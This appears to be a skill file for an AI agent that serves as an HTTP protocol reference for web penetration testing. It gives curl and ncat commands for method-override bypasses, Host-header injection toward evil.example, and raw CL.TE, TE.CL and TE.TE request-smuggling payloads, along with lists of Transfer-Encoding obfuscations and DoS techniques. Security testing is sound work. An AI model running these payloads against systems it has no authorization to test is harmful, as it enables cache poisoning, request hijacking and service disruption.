---
name: http-protocol-reference
description: >
  HTTP/1.1, HTTP/2, HTTP/3 protocol details for security testing: request
  methods, status codes, header semantics, connection management, transfer
  encodings, protocol downgrade attacks. Use when needing HTTP protocol
  reference knowledge for web security testing.
---

# HTTP Protocol Reference

## Purpose

Provide a comprehensive HTTP protocol reference for web security testers.
Understanding HTTP at the protocol level is essential for crafting attacks,
analyzing responses, and identifying vulnerabilities related to request
smuggling, header injection, caching behavior, and protocol-specific flaws
across HTTP/1.1, HTTP/2, and HTTP/3.

## Prerequisites

- cURL compiled with HTTP/2 and HTTP/3 support
- Wireshark or tcpdump for packet-level analysis
- Burp Suite or Caido for HTTP request manipulation
- ncat or socat for raw TCP connections
- openssl s_client for TLS connections
- h2spec for HTTP/2 compliance testing
- Basic understanding of TCP/IP networking

## Core Workflow

### Phase 1 — HTTP Methods and Security Implications

Understand each HTTP method and its security relevance.

```bash
# Test all standard HTTP methods on target
for method in GET HEAD POST PUT DELETE PATCH OPTIONS TRACE CONNECT; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X $method https://target.example/)
  echo "$method: $CODE"
done

# TRACE method — Cross-Site Tracing (XST)
curl -s -X TRACE https://target.example/ -H "X-Custom: test"
# If TRACE reflects headers, XST may be possible

# OPTIONS — discover allowed methods and CORS
curl -s -X OPTIONS https://target.example/api/users -i | \
  grep -iE "allow:|access-control"

# PUT/DELETE — test for unauthorized write/delete
curl -s -X PUT https://target.example/test-upload.txt \
  -d "PUT test content" -o /dev/null -w "%{http_code}"
curl -s -X DELETE https://target.example/test-upload.txt \
  -o /dev/null -w "%{http_code}"

# WebDAV methods (if enabled)
for method in PROPFIND PROPPATCH MKCOL COPY MOVE LOCK UNLOCK; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X $method https://target.example/)
  echo "$method: $CODE"
done

# Method override headers (bypass method restrictions)
curl -s -X POST https://target.example/api/users/1 \
  -H "X-HTTP-Method-Override: DELETE" -o /dev/null -w "%{http_code}"
curl -s -X POST https://target.example/api/users/1 \
  -H "X-Method-Override: PUT" -o /dev/null -w "%{http_code}"
curl -s -X POST "https://target.example/api/users/1?_method=DELETE" \
  -o /dev/null -w "%{http_code}"
```

### Phase 2 — Status Codes and Security Analysis

Map HTTP status codes to security-relevant behaviors.

```
Informational (1xx):
  100 Continue        — Used in request smuggling (CL.TE attacks)
  101 Switching        — WebSocket upgrade, protocol downgrade
  103 Early Hints      — Resource preloading, potential info leak

Success (2xx):
  200 OK              — Normal response; check for data exposure
  201 Created         — Resource creation; check for unauthorized create
  204 No Content      — Often used in CORS preflight responses

Redirection (3xx):
  301/302 Redirect    — Open redirect testing, cache poisoning
  303 See Other       — POST-redirect-GET pattern
  304 Not Modified    — Cache-based responses; timing attacks
  307/308 Redirect    — Method-preserving redirects (POST stays POST)

Client Error (4xx):
  400 Bad Request     — Input validation; check error detail exposure
  401 Unauthorized    — Authentication required; brute-force target
  403 Forbidden       — Authorization check; test for bypass
  404 Not Found       — Endpoint enumeration signal
  405 Method Not Allowed — Method restriction; test overrides
  413 Payload Too Large — Size limit indicator
  414 URI Too Long    — URL length limit (query string injection limit)
  429 Too Many Requests — Rate limiting active; test bypass
  431 Header Too Large — Header injection limit

Server Error (5xx):
  500 Internal Error  — Input caused server error; injection indicator
  502 Bad Gateway     — Backend service failure; SSRF indicator
  503 Service Unavail — DoS threshold reached
  504 Gateway Timeout — Slow backend; timing attack indicator
```

```bash
# Trigger different status codes to analyze error handling
curl -s -o /dev/null -w "%{http_code}" https://target.example/nonexistent  # 404
curl -s -o /dev/null -w "%{http_code}" -X DELETE https://target.example/  # 405
curl -s -o /dev/null -w "%{http_code}" -H "Content-Length: 99999999" \
  -X POST https://target.example/api/data -d "small"  # 413?

# Check error response body for information disclosure
curl -s https://target.example/nonexistent | head -30
curl -s -X POST https://target.example/api/login -d "invalid" | head -30
```

### Phase 3 — Headers for Security Testing

Key HTTP headers with security implications.

```bash
# Security response headers checklist
curl -sI https://target.example/ | grep -iE \
  "strict-transport|x-frame-options|x-content-type|content-security-policy|\
referrer-policy|permissions-policy|x-xss-protection|\
cross-origin-opener|cross-origin-embedder|cross-origin-resource"

# Host header manipulation
curl -s -H "Host: evil.example" https://target.example/ | head -20
curl -s -H "Host: target.example" -H "X-Forwarded-Host: evil.example" \
  https://target.example/ | head -20

# Forwarded headers (proxy chain manipulation)
curl -sI https://target.example/ \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "X-Forwarded-Proto: https" \
  -H "X-Forwarded-Host: internal.example" \
  -H "X-Real-IP: 127.0.0.1"

# Content negotiation
curl -s -H "Accept: application/xml" https://target.example/api/data | head -20
curl -s -H "Accept: text/html" https://target.example/api/data | head -20

# Cache-related headers
curl -sI https://target.example/ | grep -iE \
  "cache-control|pragma|expires|etag|last-modified|age|vary|x-cache"

# Transfer-Encoding header (request smuggling)
curl -s -H "Transfer-Encoding: chunked" -X POST https://target.example/ \
  -d "0\r\n\r\n" 2>/dev/null

# Connection header
curl -sI -H "Connection: keep-alive" https://target.example/
curl -sI -H "Connection: close" https://target.example/

# Range header (for partial content / denial of service)
curl -s -H "Range: bytes=0-100" https://target.example/large-file.pdf -o /dev/null -w "%{http_code}"
```

### Phase 4 — HTTP/1.1 Request Smuggling

Test for HTTP request smuggling vulnerabilities.

```bash
# CL.TE smuggling test (Content-Length honored by frontend, TE by backend)
printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED' | \
  ncat --ssl target.example 443

# TE.CL smuggling test (Transfer-Encoding honored by frontend, CL by backend)
printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 3\r\nTransfer-Encoding: chunked\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n' | \
  ncat --ssl target.example 443

# TE.TE obfuscation (both use TE but one can be tricked)
printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nTransfer-encoding: x\r\n\r\n1\r\nA\r\n0\r\n\r\n' | \
  ncat --ssl target.example 443

# Detect smuggling via timing difference
# Send ambiguous request and measure response timing
time printf 'POST / HTTP/1.1\r\nHost: target.example\r\nTransfer-Encoding: chunked\r\nContent-Length: 6\r\n\r\n0\r\n\r\nX' | \
  timeout 10 ncat --ssl target.example 443

# Use Burp Suite Turbo Intruder for automated smuggling detection
# Or use smuggler.py tool
python3 smuggler.py -u https://target.example/

# Transfer-Encoding obfuscation variants
# Transfer-Encoding: xchunked
# Transfer-Encoding : chunked
# Transfer-Encoding: chunked (with trailing space)
# Transfer-Encoding:
#   chunked
# X: X\nTransfer-Encoding: chunked
# Transfer-Encoding: identity, chunked
```

### Phase 5 — HTTP/2 Protocol Security

Test HTTP/2 specific attack vectors.

```bash
# Force HTTP/2 connection
curl -s --http2 https://target.example/ -I

# Check HTTP/2 support
curl -s --http2-prior-knowledge http://target.example/ -I 2>&1 | head -5

# HTTP/2 downgrade testing
curl -s --http1.1 https://target.example/ -I | head -5
curl -s --http2 https://target.example/ -I | head -5
# Compare responses for behavior differences

# HTTP/2 HPACK header compression attacks
# CRIME/BREACH-style attacks on compressed headers
# Test if responses are compressed (required for BREACH)
curl -sI -H "Accept-Encoding: gzip, deflate, br" https://target.example/ | \
  grep -i content-encoding

# HTTP/2 request smuggling (H2.CL, H2.TE)
# HTTP/2 uses framing, not Content-Length/Transfer-Encoding
# But downgrades to HTTP/1.1 on backend can reintroduce smuggling
# Use specialized tools for H2 smuggling testing

# h2spec for HTTP/2 compliance
h2spec -h target.example -p 443 --tls

# HTTP/2 specific headers
# :method, :path, :scheme, :authority (pseudo-headers)
# Test for injection in pseudo-headers via proxy tools

# HTTP/2 PUSH_PROMISE abuse
# Server push can be used for cache poisoning
curl -s --http2 https://target.example/ -v 2>&1 | grep "PUSH_PROMISE"
```

### Phase 6 — HTTP/3 and QUIC Protocol

Test HTTP/3 (QUIC-based) protocol specifics.

```bash
# Check HTTP/3 support via Alt-Svc header
curl -sI https://target.example/ | grep -i alt-svc
# Look for: h3, h3-29, h3-Q050

# Connect using HTTP/3
curl -s --http3 https://target.example/ -I 2>/dev/null

# QUIC-specific testing
# QUIC runs over UDP — different firewall rules may apply
nmap -sU -p 443 target.example

# HTTP/3 connection migration
# QUIC supports connection migration across network changes
# This can bypass IP-based rate limiting

# Check for protocol downgrade from HTTP/3 to HTTP/2 or HTTP/1.1
# Some attacks force downgrade to exploit HTTP/1.1 vulnerabilities
curl -s --http1.1 https://target.example/ -I
curl -s --http2 https://target.example/ -I
curl -s --http3 https://target.example/ -I 2>/dev/null

# 0-RTT replay attacks (QUIC early data)
# 0-RTT in QUIC/TLS 1.3 allows replaying initial requests
# Test if the server accepts replayed 0-RTT data for sensitive operations
```

### Phase 7 — Protocol-Level Attack Summary

Map protocol features to attack techniques.

```
HTTP/1.1 Attacks:
  - Request smuggling (CL.TE, TE.CL, TE.TE)
  - Header injection via CRLF
  - Response splitting
  - Cache poisoning via Host/X-Forwarded-Host
  - Slow HTTP attacks (Slowloris, Slow POST)
  - HTTP verb tampering
  - Transfer-Encoding manipulation

HTTP/2 Attacks:
  - H2 request smuggling (H2.CL, H2.TE desync)
  - HPACK bomb (header compression DoS)
  - Stream multiplexing abuse
  - Push promise cache poisoning
  - Pseudo-header injection
  - Protocol downgrade to HTTP/1.1

HTTP/3 (QUIC) Attacks:
  - Connection migration (IP-based bypass)
  - 0-RTT replay attacks
  - Protocol downgrade
  - UDP amplification
  - Version negotiation manipulation
```

## Quick Reference

| Protocol Feature   | Security Test                        | Tool                    |
|--------------------|--------------------------------------|-------------------------|
| HTTP Methods       | Method enumeration and override      | curl, Burp Suite        |
| Status Codes       | Error-based information disclosure   | curl, ffuf              |
| Headers            | Host injection, forwarded headers    | curl, Burp              |
| CL/TE Smuggling    | Desync between proxies               | smuggler.py, Burp Turbo |
| HTTP/2 Framing     | H2 smuggling, HPACK attacks          | h2spec, Burp            |
| HTTP/3 QUIC        | Connection migration, 0-RTT replay   | curl --http3, quiche    |
| Caching            | Cache poisoning via unkeyed headers  | curl, Param Miner       |
| Encoding           | Transfer-Encoding manipulation       | ncat, raw TCP           |
| Connection         | Keep-alive abuse, connection reuse   | ncat, curl              |

## Constraints

- Raw TCP/TLS manipulation requires ncat or similar tools, not just cURL
- HTTP/2 smuggling requires specialized proxy tools; standard cURL may not suffice
- HTTP/3 testing requires cURL compiled with QUIC support or specialized clients
- Request smuggling tests can affect other users on shared infrastructure — test carefully
- Protocol downgrade attacks require the ability to manipulate the network path
- 0-RTT replay testing requires TLS 1.3 and QUIC-capable clients
- Slow HTTP attacks are denial-of-service and must be authorized explicitly
- Some CDNs normalize HTTP requests, making smuggling tests ineffective from external
- Always coordinate protocol-level testing with the operations team
- Document the exact protocol versions used in each test for reproducibility
